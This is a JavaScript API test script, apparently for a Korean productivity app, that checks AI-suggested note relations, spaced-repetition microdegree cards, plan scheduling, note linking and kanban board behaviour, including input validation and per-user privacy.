    d1(`INSERT INTO note_rel (id, user_id, src_id, dst_id, rel, status, origin, confidence, evidence, created_at, updated_at) VALUES ('${s1}', '${aId}', '${n3.id}', '${n2.id}', 'part_of', 'suggested', 'ai', 0.82, '근거 한 줄', ${t0}, ${t0}), ('${s2}', '${aId}', '${n3.id}', '${n1.id}', 'contrasts_with', 'suggested', 'ai', 0.7, NULL, ${t0}, ${t0})`);
    r = await call("a", "GET", "/rels");
    ok(r.status === 200 && r.data.counts.suggested === 2 && r.data.rels[0].id === s1 && r.data.rels[0].src_title === "풋옵션 " + tag && r.data.rels[0].ko === "부분", "inbox: suggestions listed with titles · Korean label · highest confidence first");
    r = await call("b", "GET", "/rels"); ok(!r.data.rels.some((x) => x.id === s1), "inbox: only my own suggestions");
    r = await call("b", "PATCH", "/rels/" + s1, { action: "confirm" }); ok(r.status === 404, "inbox: can't confirm someone else's suggestion");
    r = await call("a", "PATCH", "/rels/" + s1, { action: "confirm", rel: "example_of" });
    ok(r.status === 200 && r.data.rel.status === "confirmed" && r.data.rel.rel === "example_of" && r.data.rel.origin === "ai", "inbox: '다른 종류' confirms with the human's type");
    r = await call("a", "PATCH", "/rels/" + s2, { action: "reject" });
    ok(r.status === 200 && r.data.rel.status === "rejected", "inbox: reject");
    r = await call("a", "GET", "/rels?status=all");
    ok(!r.data.rels.some((x) => x.id === s2) && d1(`SELECT status FROM note_rel WHERE id = '${s2}'`)[0]?.status === "rejected", "inbox: rejected pair kept (never re-suggested) but hidden from lists and graph");
    r = await call("a", "DELETE", `/rels/pair?a=${n2.id}&b=${n1.id}`); ok(r.status === 200 && r.data.prev?.rel === "example_of", "rels: delete by pair (undo of a fresh relation)");
    // 새 노트 자리 제안 · 판정 기록
    r = await call("a", "GET", `/notes/${n3.id}/sort`); ok(r.status === 200 && r.data.show === false && r.data.reason === "not-root", "sort chip: only for top-level (Unsorted) notes");
    r = await call("a", "GET", `/notes/${n2.id}/sort`); ok(r.status === 200 && r.data.show === false && r.data.reason === "short", "sort chip: one-line notes never get a chip (cold-start prototypes misjudge short text)");
    r = await call("a", "GET", `/notes/${n1.id}/sort`); ok(r.status === 200 && typeof r.data.show === "boolean" && (r.data.reason === "no-ai" || (r.data.log_id && "unknown" in (r.data.probabilities || {}))), `sort chip: embed-proto over 5 concepts + unknown (${r.data.concept} ${r.data.confidence})`);
    if (r.data.log_id) {
      const lid = r.data.log_id;
      r = await call("b", "POST", `/notes/${n1.id}/sort`, { log_id: lid, picked: "AI & Dev" }); ok(r.status === 404, "sort chip: can't answer someone else's suggestion");
      r = await call("a", "POST", `/notes/${n1.id}/sort`, { log_id: lid, picked: null });
      ok(r.status === 200 && d1(`SELECT outcome FROM decide_log WHERE id = '${lid}'`)[0]?.outcome === "rejected", "sort chip: '아니요' is recorded as the human outcome");
      r = await call("a", "GET", `/notes/${n1.id}/sort`); ok(r.data.show === false && r.data.reason === "answered", "sort chip: never asked again once answered");
    }
    r = await call("a", "GET", "/decide/stats"); ok(r.status === 403, "decide stats: admins only");
    r = await call("a", "POST", "/decide/run", { questions: qx }); ok(r.status === 403, "decide run (eval API): admins only");
    await call("a", "DELETE", "/notes/" + n3.id); await call("a", "DELETE", "/notes/" + n1.id); await call("a", "DELETE", "/notes/" + n2.id);
    ok(d1(`SELECT COUNT(*) n FROM note_rel WHERE id IN ('${s1}','${s2}')`)[0].n === 0, "rels: deleting a note removes its relations");
  }
  // 경영 마이크로디그리: 카드 읽음 → 복습(1 → 3 → 7 → 21 → 60일) → 하루 기록 (모듈 · 카드 id 는 public/mba/index.json 에 있어야 해요)
  r = await call("a", "GET", "/mba/state"); ok(r.status === 200 && Array.isArray(r.data.items) && Array.isArray(r.data.due) && Array.isArray(r.data.days), "mba: state");
  r = await call("a", "PUT", "/mba/read", { module: "accounting", card: "profit-vs-revenue", correct: 2, total: 3 });
  { const it = r.data.items?.find((x) => x.module === "accounting" && x.card === "profit-vs-revenue"); ok(r.status === 200 && it?.stage === 1 && it.correct === 2 && it.due_day > r.data.today, "mba: read → stage 1, due tomorrow"); }
  r = await call("a", "PUT", "/mba/read", { module: "accounting", card: "nope" }); ok(r.status === 400, "mba: unknown card → 400");
  r = await call("a", "PUT", "/mba/read", { module: "../x", card: "profit-vs-revenue" }); ok(r.status === 400, "mba: bad module id → 400");
  r = await call("a", "PUT", "/mba/read", { module: "accounting", card: "profit-vs-revenue", correct: 4, total: 3 }); ok(r.status === 400, "mba: correct > total → 400");
  r = await call("a", "PUT", "/mba/review", { results: [{ module: "accounting", card: "profit-vs-revenue", correct: 1, total: 1 }] });
  { const it = r.data.items?.find((x) => x.card === "profit-vs-revenue"); ok(r.status === 200 && it?.stage === 2 && it.reviews === 1, "mba: review pass → stage 2 (3일 뒤)"); }
  r = await call("a", "PUT", "/mba/review", { results: [{ module: "accounting", card: "profit-vs-revenue", correct: 0, total: 1 }] });
  { const it = r.data.items?.find((x) => x.card === "profit-vs-revenue"); ok(it?.stage === 1 && it.reviews === 2 && it.due_day > r.data.today, "mba: review fail → one stage back, tomorrow"); }
  r = await call("a", "PUT", "/mba/review", { results: "x" }); ok(r.status === 400, "mba: review without list → 400");
  r = await call("a", "PUT", "/mba/day", { minutes: 12 }); r = await call("a", "PUT", "/mba/day", { minutes: 5, plan: "내일 아침 지하철에서 퀴즈" });
  { const d = r.data.days?.find((x) => x.day === r.data.today); ok(r.status === 200 && d?.minutes === 17 && d.plan === "내일 아침 지하철에서 퀴즈", "mba: day minutes add up + plan"); }
  r = await call("a", "PUT", "/mba/day", {}); ok(r.status === 400, "mba: empty day → 400");
  // 개발 흐름 마이크로디그리: 같은 모양의 /dev/* — dev_* 표에 따로 남고, 경영 기록과 섞이지 않아요
  { const di = await (await fetch(BASE + "/dev/index.json")).json(), dm = di.modules.find((m) => m.id === "security") || di.modules[0], dc = dm.cards[0].id;
    ok(di.modules.length === 12 && di.modules.every((m) => m.cards.length === 20 && m.cases.length === 2 && m.problems.length === 15), "dev: 12 modules × 20 cards · 2 cases · 15 problems");
    r = await call("a", "GET", "/dev/state"); ok(r.status === 200 && Array.isArray(r.data.items) && Array.isArray(r.data.due), "dev: state");
    r = await call("a", "PUT", "/dev/read", { module: dm.id, card: dc, correct: 1, total: 2 });
    { const it = r.data.items?.find((x) => x.module === dm.id && x.card === dc); ok(r.status === 200 && it?.stage === 1 && it.due_day > r.data.today, "dev: read → stage 1, due tomorrow"); }
    r = await call("a", "GET", "/mba/state"); ok(!r.data.items.some((x) => x.module === dm.id && x.card === dc), "dev: reads stay out of mba state");
    r = await call("a", "PUT", "/dev/read", { module: "accounting", card: "profit-vs-revenue" }); ok(r.status === 400, "dev: mba module id → 400");
    r = await call("a", "PUT", "/dev/review", { results: [{ module: dm.id, card: dc, correct: 1, total: 1 }] });
    { const it = r.data.items?.find((x) => x.card === dc && x.module === dm.id); ok(it?.stage === 2 && it.reviews === 1, "dev: review pass → stage 2"); }
    r = await call("a", "PUT", "/dev/done", { module: dm.id, item: dm.problems[0].id, kind: "problem", score: 1, total: 1 }); ok(r.status === 200 && r.data.done.some((x) => x.item === dm.problems[0].id && x.score === 1), "dev: meeting problem done");
    r = await call("a", "PUT", "/dev/done", { module: dm.id, item: "nope", kind: "case" }); ok(r.status === 400, "dev: unknown case → 400");
    r = await call("a", "PUT", "/dev/day", { minutes: 9, plan: "내일 회의실 2문제" }); { const d = r.data.days?.find((x) => x.day === r.data.today); ok(d?.minutes === 9 && d.plan === "내일 회의실 2문제", "dev: day minutes + plan"); }
    r = await call("b", "GET", "/dev/state"); ok(r.status === 200 && !r.data.items.some((x) => x.card === dc && x.module === dm.id), "dev: private per user");
    r = await call("a", "POST", "/dev/ask?stream=0", { module: dm.id, card: "week", messages: [] }); ok(r.status === 400, "dev: AI 질문 (week) without question → 400");
    r = await call("a", "POST", "/dev/ask?stream=0", { module: "nope", card: "week", messages: [{ role: "user", content: "x" }] }); ok(r.status === 400, "dev: AI 질문 (week) unknown module → 400");
    r = await call("a", "POST", "/mba/ask?stream=0", { module: "accounting", card: "week", messages: [{ role: "user", content: "x" }] }); ok(r.status === 400, "mba: no week scope (dev only) → 400"); }
  // 케이스 · 연습문제 · 강의 끝냄 (v2) — id 는 index.json 에서 골라요
  { const mi = await (await fetch(BASE + "/mba/index.json")).json(), mm = mi.modules.find((m) => m.cases?.length && m.problems?.length && m.lectures?.length);
    ok(mi.modules.every((m) => m.cards.length >= 30), "mba: every module has 30+ cards");
    if (!mm) ok(false, "mba: index has a module with cases · problems · lectures");
    else {
      const pr = mm.problems[0].id, cs = mm.cases[0].id, lc = mm.lectures[0].id;
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: pr, kind: "problem", score: 1, total: 1 });
      ok(r.status === 200 && r.data.done?.some((x) => x.item === pr && x.kind === "problem" && x.score === 1 && x.total === 1), "mba: problem done with score");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: pr, kind: "problem", score: 0, total: 1 });
      ok(r.data.done?.filter((x) => x.item === pr).length === 1 && r.data.done.find((x) => x.item === pr).score === 0, "mba: problem retry keeps last attempt");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: cs, kind: "case" }); ok(r.status === 200 && r.data.done?.some((x) => x.item === cs && x.kind === "case"), "mba: case done");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: cs, kind: "case", done: false }); ok(r.status === 200 && !r.data.done?.some((x) => x.item === cs), "mba: case undo");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: lc, kind: "lecture" }); ok(r.status === 200 && r.data.done?.some((x) => x.item === lc && x.kind === "lecture"), "mba: lecture done");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: "nope", kind: "case" }); ok(r.status === 400, "mba: unknown item → 400");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: pr, kind: "case" }); ok(r.status === 400, "mba: item with wrong kind → 400");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: pr, kind: "problem", score: 2, total: 1 }); ok(r.status === 400, "mba: score > total → 400");
      r = await call("a", "PUT", "/mba/done", { module: mm.id, item: pr, kind: "quiz" }); ok(r.status === 400, "mba: bad kind → 400");
      r = await call("b", "GET", "/mba/state"); ok(r.status === 200 && !(r.data.done || []).length, "mba: done is private per user");
    }
  }
  r = await call("b", "GET", "/mba/state"); ok(r.status === 200 && !r.data.items.length && !r.data.days.length && Array.isArray(r.data.done), "mba: private per user");
  r = await call("a", "POST", "/mba/ask", { module: "accounting", card: "nope", messages: [{ role: "user", content: "?" }] }); ok(r.status === 400, "mba: ask unknown card → 400");
  r = await call("a", "POST", "/mba/ask", { module: "accounting", card: "profit-vs-revenue", messages: [] }); ok(r.status === 400, "mba: ask without question → 400");
  // 1~5순위 (1 = 가장 급함) 로도 받아요 — 저장은 예전 값 그대로
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: "1" }); ok(r.status === 200 && r.data.plan.priority === "max", "plan priority: '1' → max");
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: 5 }); ok(r.status === 200 && r.data.plan.priority === "low", "plan priority: 5 → low");
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: 3 }); ok(r.status === 200 && r.data.plan.priority === "high", "plan priority: 3 → high");
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: 0 }); ok(r.status === 400, "plan priority: 0 → 400");
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: "" }); ok(r.status === 200 && r.data.plan.priority === null, "plan priority: '' clears");
  // 체크리스트 예상 시간: 시각 없이 mins 만
  // 계획 길이는 1분 단위 (예전엔 5분 미만을 막았어요)
  r = await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-27", text: "3분 스트레칭", start: "07:03", mins: 3 }); ok(r.status === 201 && r.data.plan.mins === 3 && r.data.plan.start === "07:03", "plan mins: 3분 · 07:03 ok");
  { const sid = r.data.plan.id;
    r = await call("a", "PATCH", "/plans/" + sid, { mins: 1 }); ok(r.status === 200 && r.data.plan.mins === 1, "plan mins: 1분으로 고치기");
    await call("a", "DELETE", "/plans/" + sid); }
  r = await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-27", text: "0분", start: "07:10", mins: 0 }); ok(r.status === 400, "plan mins: 0분 → 400");
  r = await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-28", text: "예상 시간 있는 할 일", mins: 120, priority: 2 });
  ok(r.status === 201 && r.data.plan.start === null && r.data.plan.mins === 120 && r.data.plan.priority === "xhigh", "checklist: mins without start + priority 2");
  { const hid = r.data.plan.id;
    r = await call("a", "PATCH", "/plans/" + hid, { mins: null }); ok(r.status === 200 && r.data.plan.mins === null, "checklist: mins null clears");
    r = await call("a", "PATCH", "/plans/" + hid, { mins: 3 }); ok(r.status === 200 && r.data.plan.mins === 3, "checklist: mins 3 → 3분 (1분 단위)");
    r = await call("a", "PATCH", "/plans/" + hid, { mins: 0 }); ok(r.status === 400, "checklist: mins 0 → 400");
    await call("a", "DELETE", "/plans/" + hid); }
  r = await call("a", "PATCH", "/plans/" + ppid, { start: "14:35", mins: 5 }); ok(r.status === 200 && r.data.plan.start === "14:35" && r.data.plan.mins === 5, "plan: 5-minute slot");
  // 못함(빨간 표시): 켜면 끝냄은 꺼지고, 끝냄을 켜면 못함이 꺼지고, 다른 날로 미루면 지워져요
  r = await call("a", "PATCH", "/plans/" + ppid, { done: true }); r = await call("a", "PATCH", "/plans/" + ppid, { missed: true }); ok(r.status === 200 && r.data.plan.missed === 1 && r.data.plan.done === 0, "missed: on clears done");
  r = await call("a", "GET", "/plans?periods=" + r.data.plan.period); ok(r.data.plans.find((x) => x.id === ppid)?.missed === 1, "missed: saved");
  r = await call("a", "PATCH", "/plans/" + ppid, { done: true }); ok(r.data.plan.done === 1 && r.data.plan.missed === 0, "missed: done clears missed");
  r = await call("a", "PATCH", "/plans/" + ppid, { missed: true }); r = await call("a", "PATCH", "/plans/" + ppid, { period: "D:2031-01-02" }); ok(r.data.plan.missed === 0, "missed: moving to another day clears it");
  r = await call("a", "PUT", "/records/self", { day: "2026-09-28", self: 150 }); ok(r.status === 400, "self score: out of range → 400");
  r = await call("a", "PUT", "/records/self", { day: "2026-09-28", self: 85 }); ok(r.status === 200 && r.data.self === 85, "self score: saved 85");
  r = await call("a", "GET", "/records/recent?to=2026-09-28&days=7"); ok(r.status === 200 && Array.isArray(r.data.days) && r.data.days.every((d) => "ai_score" in d), "records/recent: returns AI score field");
  r = await call("a", "PUT", "/records/self", { day: "2026-09-28", self: null }); ok(r.status === 200 && r.data.self === null, "self score: cleared");
  r = await call("a", "GET", "/plans?days=2026-09-20..2026-09-30"); ok(r.status === 200 && r.data.plans.some((p) => p.period === "D:2026-09-28"), "plans: day range in one request");
  r = await call("a", "GET", "/plans?days=2026-01-01..2026-12-31"); ok(r.status === 200 && r.data.plans.length === 0, "plans: day range over 62 days ignored");
  await call("a", "DELETE", "/plans/" + ppid); }
r = await call("a", "POST", "/plans", { scope: "year", period: "Y:2026", text: "정보처리기사 합격" }); ok(r.status === 201, "create year plan");
r = await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-27", text: "어제 못한 일" }); ok(r.status === 201, "create yesterday plan");
r = await call("a", "POST", "/plans", { scope: "day", period: "2026-09-28", text: "bad" }); ok(r.status === 400, "bad period rejected");
r = await call("a", "PATCH", "/plans/" + pid, { done: true }); ok(r.data.plan.done === 1, "toggle done");
if (jar.b) { r = await call("b", "PATCH", "/plans/" + pid, { done: false }); ok(r.status === 403, "other user cannot edit plan"); }
r = await call("a", "POST", "/plans/carry", { scope: "day", from: "D:2026-09-27", to: "D:2026-09-28" }); ok(r.data.moved === 1, "carry over");
r = await call("a", "GET", "/plans?periods=D:2026-09-28,Y:2026"); ok(r.data.plans.length === 3, "list plans: " + r.data.plans.length);
r = await call("a", "GET", "/plans/heatmap?year=2026"); ok(r.data.days.length === 1 && r.data.days[0].done === 1, "heatmap");
r = await call("a", "GET", "/summary?periods=D:2026-09-28"); ok(r.data.rows.length >= 1, "summary");

r = await call("a", "POST", "/logs", { day: "2026-09-28", at: "09:10", text: "단어 끝!", kind: "done" }); ok(r.status === 201, "create log");
r = await call("a", "GET", "/logs?day=2026-09-28"); ok(r.data.logs.length === 1, "list logs");

r = await call("a", "POST", "/notes", { title: "자료구조", body: "# 자료구조\n스택과 큐 #cs #자료구조\n[[알고리즘]] 참고" }); ok(r.status === 201, "create note"); const n1 = r.data.note.id;
r = await call("a", "POST", "/notes", { title: "알고리즘", body: "정렬 정리. [[자료구조]]로 돌아가기 #cs" }); ok(r.status === 201, "create note 2"); const n2 = r.data.note.id;
r = await call("a", "POST", "/notes", { title: "자료구조", body: "" }); ok(r.status === 409, "duplicate title 409");
r = await call("a", "GET", "/notes/" + n2); ok(r.data.backlinks.length === 1 && r.data.backlinks[0].id === n1, "backlinks");
r = await call("a", "GET", "/tags"); ok(r.data.tags.find((t) => t.tag === "cs")?.count === 2, "tags");
r = await call("a", "GET", "/graph"); ok(r.data.nodes.length >= 2 && r.data.edges.length >= 2, "graph");
r = await call("a", "GET", "/search?q=" + encodeURIComponent("스택")); ok(r.data.notes.some((n) => n.id === n1) && !r.data.notes.some((n) => n.id === n2), "search");
r = await call("a", "GET", "/notes/resolve?title=" + encodeURIComponent("알고리즘")); ok(r.data.id === n2, "resolve");
// v14: 그래프에서 클릭으로 연결 → 본문 끝 "## 연결" 에 [[제목]] · 끊기 · 페이지(parent_id) · 경로
r = await call("a", "POST", "/notes/" + n2 + "/link", { title: "그래프 연결" }); ok(r.status === 200 && r.data.added && /## 연결\n- \[\[그래프 연결\]\]\n$/.test(r.data.note.body), "link: appends [[title]] under ## 연결");
r = await call("a", "POST", "/notes/" + n2 + "/link", { title: "그래프 연결" }); ok(r.status === 200 && r.data.added === false, "link: same title twice → added false");
r = await call("a", "POST", "/notes/" + n2 + "/link", { title: "알고리즘" }); ok(r.status === 400, "link: self → 400");
r = await call("a", "GET", "/graph"); ok(r.data.edges.some((e) => e.src_id === n2 && e.dst_title === "그래프 연결"), "link: shows up in /graph edges");
r = await call("a", "DELETE", "/notes/" + n2 + "/link?title=" + encodeURIComponent("그래프 연결")); ok(r.status === 200 && r.data.removed && !r.data.note.body.includes("## 연결") && !r.data.note.body.includes("그래프 연결"), "unlink: removes line and empty ## 연결");
r = await call("b", "POST", "/notes/" + n2 + "/link", { title: "x" }); ok(r.status === 404, "link: other's note → 404");
r = await call("a", "POST", "/notes", { title: "하위 페이지", parent_id: n1, body: "# 하위" }); ok(r.status === 201 && r.data.note.parent_id === n1, "page: create with parent_id"); const pg = r.data.note.id;
r = await call("a", "GET", "/notes/" + pg); ok(r.data.crumbs.length === 1 && r.data.crumbs[0].id === n1, "page: crumbs");
r = await call("a", "GET", "/notes/" + n1); ok(r.data.children.length === 1 && r.data.children[0].id === pg, "page: children");
r = await call("a", "POST", "/notes", { title: "부모 없음", parent_id: "nope" }); ok(r.status === 404, "page: unknown parent → 404");
r = await call("a", "PUT", "/notes/" + pg, { parent_id: pg }); ok(r.status === 400, "page: self parent → 400");
r = await call("a", "PUT", "/notes/" + pg, { parent_id: null }); ok(r.status === 200 && r.data.note.parent_id === null, "page: move to top");
// ---------- 할 일 보드 (2026-10-24): 새 칸(칸 · 프로젝트 · 마감일 · 작은 할 일 · 메모 · 순서) · 검사 · 남의 것 · '완료' 칸 = done ----------
await section("board", async () => {
  const M = await import("../public/js/board/model.js");
  const P = (b) => call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-28", text: "보드 검사", ...b });
  let r = await P({ project: "  논문  ", due: "2026-09-30", subtasks: [{ t: " 읽기 ", d: true }, { t: "정리" }], note: "메모", status: "doing", sort: 5 });
  const bp = r.data?.plan;
  ok(r.status === 201 && bp.project === "논문" && bp.due === "2026-09-30" && bp.status === "doing" && bp.note === "메모" && bp.sort === 5 && bp.done === 0, "board: POST takes status · project · due · note · sort");
  ok(Array.isArray(bp?.subtasks) && bp.subtasks.length === 2 && bp.subtasks[0].t === "읽기" && bp.subtasks[0].d === 1 && bp.subtasks[1].d === 0, "board: subtasks trimmed + d as 0/1");
  r = await P({ status: "done" }); const bd = r.data?.plan;
  ok(r.status === 201 && bd.done === 1 && bd.done_at > 0 && bd.status === "done", "board: POST into 완료 → done 1 + done_at");
  r = await P({}); const old = r.data?.plan;
  ok(r.status === 201 && old.status === null && old.project === null && old.due === null && old.subtasks === null && old.note === null, "board: old-style POST leaves new fields empty");
  const bad = [[{ project: "x".repeat(31) }, "project > 30"], [{ due: "2026-9-1" }, "due format"], [{ subtasks: Array.from({ length: 21 }, (_, i) => ({ t: "s" + i })) }, "subtasks > 20"], [{ subtasks: ["str"] }, "subtask not object"],
    [{ subtasks: [{ t: "x".repeat(101) }] }, "subtask > 100"], [{ subtasks: [{ t: "  " }] }, "empty subtask"], [{ subtasks: { t: "a" } }, "subtasks not list"], [{ note: "x".repeat(2001) }, "note > 2000"], [{ status: "Bad Id!" }, "status format"], [{ sort: "abc" }, "sort NaN"]];
  for (const [b, why] of bad) { r = await call("a", "PATCH", "/plans/" + bp.id, b); ok(r.status === 400, "board: PATCH rejects " + why); }
  r = await P({ due: "2026-13-01" }); ok(r.status === 400, "board: POST rejects bad due");
  // '완료' 칸 ↔ done 맞추기
  r = await call("a", "PATCH", "/plans/" + bp.id, { status: "done" }); ok(r.status === 200 && r.data.plan.done === 1 && r.data.plan.done_at > 0 && r.data.plan.status === "done", "board: move into 완료 → done 1");
  r = await call("a", "PATCH", "/plans/" + bp.id, { status: "doing", sort: 7.5 }); ok(r.status === 200 && r.data.plan.done === 0 && r.data.plan.done_at === null && r.data.plan.sort === 7.5, "board: move out of 완료 → done 0 + sort saved");
  r = await call("a", "PATCH", "/plans/" + bp.id, { done: true }); ok(r.data?.plan?.status === "done" && r.data.plan.done === 1, "board: list check → status done");
  r = await call("a", "PATCH", "/plans/" + bp.id, { done: false }); ok(r.data?.plan?.status === null && r.data.plan.done === 0, "board: list uncheck → back to 할 일 (status null)");
  r = await call("a", "PATCH", "/plans/" + bp.id, { status: "done" }); r = await call("a", "PATCH", "/plans/" + bp.id, { missed: true }); ok(r.data?.plan?.status === null && r.data.plan.done === 0 && r.data.plan.missed === 1, "board: 못함 from 완료 → status cleared");
  r = await call("a", "PATCH", "/plans/" + bp.id, { missed: false, status: null, subtasks: [{ t: "a", d: 1 }, { t: "b", d: 1 }, { t: "c", d: 0 }], project: "", note: null }); ok(r.status === 200 && r.data.plan.project === null && r.data.plan.subtasks.length === 3, "board: PATCH subtasks · empty project → null");
  r = await call("a", "PATCH", "/plans/" + old.id, { done: true }); ok(r.data?.plan?.done === 1 && r.data.plan.status === "done", "board: old row check still works");
  r = await call("a", "GET", "/plans?periods=D:2026-09-28"); ok(r.status === 200 && Array.isArray(r.data.plans.find((x) => x.id === bp.id)?.subtasks), "board: GET /plans returns subtasks as a list");
  // 보드 목록: 열린 일 + 끝낸 일, 시간 있는 일정 · 못함은 빼요 · 내 것만
  const timed = (await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-28", text: "시간 일정", start: "09:00", mins: 30 })).data.plan;
  const far = (await call("a", "POST", "/plans", { scope: "day", period: "D:2026-01-02", text: "먼 옛날", due: "2026-01-05" })).data.plan;
  const farNo = (await call("a", "POST", "/plans", { scope: "day", period: "D:2026-01-02", text: "먼 옛날 그냥" })).data.plan;
  r = await call("a", "GET", "/plans/board?since=2026-09-01&done_since=0"); const ids = (r.data?.plans || []).map((x) => x.id);
  ok(r.status === 200 && ids.includes(bp.id) && ids.includes(bd.id) && ids.includes(old.id) && ids.includes(far.id) && !ids.includes(farNo.id) && !ids.includes(timed.id), "board: GET /plans/board = open since · due/status any day · done · no timed");
  r = await call("a", "GET", "/plans/board?since=2026-09-01&done_since=" + (Date.now() + 60000)); ok(!(r.data?.plans || []).some((x) => x.id === bd.id), "board: done_since hides older done");
  r = await call("a", "GET", "/plans/board?since=bad"); ok(r.status === 400, "board: bad since 400");
  r = await call("b", "GET", "/plans/board?since=2026-01-01&done_since=0"); ok(r.status === 200 && !(r.data?.plans || []).some((x) => x.id === bp.id), "board: others can't see my board items");
  r = await call("b", "PATCH", "/plans/" + bp.id, { status: "doing" }); ok(r.status === 403, "board: others can't move my card");
  r = await call("b", "PATCH", "/plans/" + bp.id, { subtasks: [] }); ok(r.status === 403, "board: others can't edit my subtasks");
  // 칸 설정
  // 하는 날 없는 카드 (period "B:", 2026-12-31): 보드에만 있고 하루 목록 · 하루 점수에는 안 들어가요. 날을 넣으면 그날 것, 빼면 다시 보드에만
  const day0 = "2026-09-29", onDay = async (id) => ((await call("a", "GET", "/plans?periods=D:" + day0)).data?.plans || []).some((x) => x.id === id);
  const onBoard = async (id, who = "a") => ((await call(who, "GET", "/plans/board?since=2026-12-01&done_since=0")).data?.plans || []).some((x) => x.id === id);
  const total = async () => (await call("a", "POST", "/records", { day: day0 })).data?.record;
  const base = await P({ period: "D:" + day0, text: "그날 할 일" }), rec0 = await total();
  r = await P({ period: "B:", text: "언젠가 할 일" }); const nd = r.data?.plan;
  ok(r.status === 201 && nd?.period === "B:" && nd.scope === "day" && (await onBoard(nd.id)) && !(await onDay(nd.id)), "board undated: POST period B: → on the board, not on a day");
  r = await P({ period: "B:", text: "날 없이 끝낸 일", status: "done" }); const ndd = r.data?.plan, rec1 = await total();
  ok(ndd?.done === 1 && (await onBoard(ndd.id)) && rec1.score === rec0.score && rec1.total === rec0.total && rec1.done === rec0.done, "board undated: open or done, it doesn't touch the day score");
  r = await call("a", "PATCH", "/plans/" + nd?.id, { period: "D:" + day0 }); const rec2 = await total();
  ok(r.status === 200 && (await onDay(nd.id)) && (await onBoard(nd.id)) === false && rec2.total === rec0.total + 1, "board undated: giving it a day puts it in that day's list and score");
  r = await call("a", "PATCH", "/plans/" + nd?.id, { missed: true }); r = await call("a", "PATCH", "/plans/" + nd?.id, { period: "B:" }); const rec3 = await total();
  ok(r.status === 200 && r.data.plan.period === "B:" && r.data.plan.missed === 0 && !(await onDay(nd.id)) && (await onBoard(nd.id)) && rec3.total === rec0.total && rec3.score === rec0.score, "board undated: taking the day off → board only, score back, 못함 cleared");
  r = await P({ period: "B:", start: "09:00" }); ok(r.status === 400, "board undated: POST with a start time 400");
  r = await call("a", "PATCH", "/plans/" + nd?.id, { start: "09:00" }); ok(r.status === 400, "board undated: PATCH start without a day 400");
  r = await call("a", "PATCH", "/plans/" + nd?.id, { start: "09:00", mins: 30, period: "D:" + day0 }); ok(r.status === 200 && r.data.plan.start === "09:00", "board undated: start together with a day is fine");
  r = await call("a", "PATCH", "/plans/" + nd?.id, { period: "B:" }); ok(r.status === 200 && r.data.plan.start === null && r.data.plan.mins === 30, "board undated: taking the day off a timed plan clears its start");
  r = await call("a", "POST", "/plans", { scope: "week", period: "B:", text: "x" }); ok(r.status === 400, "board undated: only for day plans");
  r = await call("a", "POST", "/plans/carry", { scope: "day", from: "B:", to: "D:" + day0 }); const c1 = r.status; r = await call("a", "POST", "/plans/carry", { scope: "day", from: "D:" + day0, to: "B:" }); ok(c1 === 400 && r.status === 400, "board undated: carry only moves between days");
  r = await call("a", "GET", "/plans?periods=B:"); const mine = (r.data?.plans || []).some((x) => x.id === nd?.id);
  const aId = (await call("a", "GET", "/me")).data?.user?.id; r = await call("b", "GET", "/plans?periods=B:&user=" + aId);
  ok(mine && !!aId && !(r.data?.plans || []).length, "board undated: I can read mine, friends can't");
  for (const x of [nd, ndd, base.data?.plan]) if (x) await call("a", "DELETE", "/plans/" + x.id);
  await total();
  r = await call("a", "GET", "/plans/board/cols"); ok(r.status === 200 && r.data.cols.map((c) => c.id).join() === "todo,doing,done" && r.data.updated_at === 0, "board cols: default 할 일 · 진행 중 · 완료");
  r = await call("a", "PUT", "/plans/board/cols", { cols: [{ id: "todo", name: "할 일" }, { id: "doing", name: "진행" }] }); ok(r.status === 400, "board cols: can't remove 완료");
  r = await call("a", "PUT", "/plans/board/cols", { cols: [{ id: "todo", name: "할 일" }, { id: "todo", name: "또" }, { id: "done", name: "완료" }] }); ok(r.status === 400, "board cols: duplicate id 400");
  r = await call("a", "PUT", "/plans/board/cols", { cols: [{ id: "todo", name: "" }, { id: "done", name: "완료" }] }); ok(r.status === 400, "board cols: empty name 400");
  r = await call("a", "PUT", "/plans/board/cols", { cols: Array.from({ length: 9 }, (_, i) => ({ id: i ? (i === 8 ? "done" : "c-" + i) : "todo", name: "칸" + i })) }); ok(r.status === 400, "board cols: max 8");
  r = await call("a", "PUT", "/plans/board/cols", { tags: { 논문: "neon" } }); ok(r.status === 400, "board cols: bad tag color 400");
  r = await call("a", "PUT", "/plans/board/cols", { cols: [{ id: "todo", name: "할 것" }, { id: "doing", name: "진행 중" }, { id: "c-review", name: "검토" }, { id: "done", name: "완료" }], tags: { 논문: "violet" } });
  ok(r.status === 200 && r.data.cols.length === 4 && r.data.cols[0].name === "할 것" && r.data.tags.논문 === "violet", "board cols: rename + custom column + tag color");
  await call("a", "PATCH", "/plans/" + bp.id, { status: "c-review" });
  r = await call("a", "PUT", "/plans/board/cols", { cols: [{ id: "todo", name: "할 것" }, { id: "doing", name: "진행 중" }, { id: "done", name: "완료" }] });
  ok(r.status === 200 && r.data.moved === 1 && r.data.tags.논문 === "violet", "board cols: removing a column moves its cards (tags kept)");
  r = await call("a", "GET", "/plans?periods=D:2026-09-28"); ok(r.data.plans.find((x) => x.id === bp.id)?.status === null, "board cols: moved card is back in 할 일");
  r = await call("b", "GET", "/plans/board/cols"); ok(r.status === 200 && r.data.cols.length === 3 && r.data.cols[0].name === "할 일" && !r.data.tags.논문, "board cols: per user");
  // 계산 (화면 없이)
  const t = new Date(2026, 9, 21); // 수요일
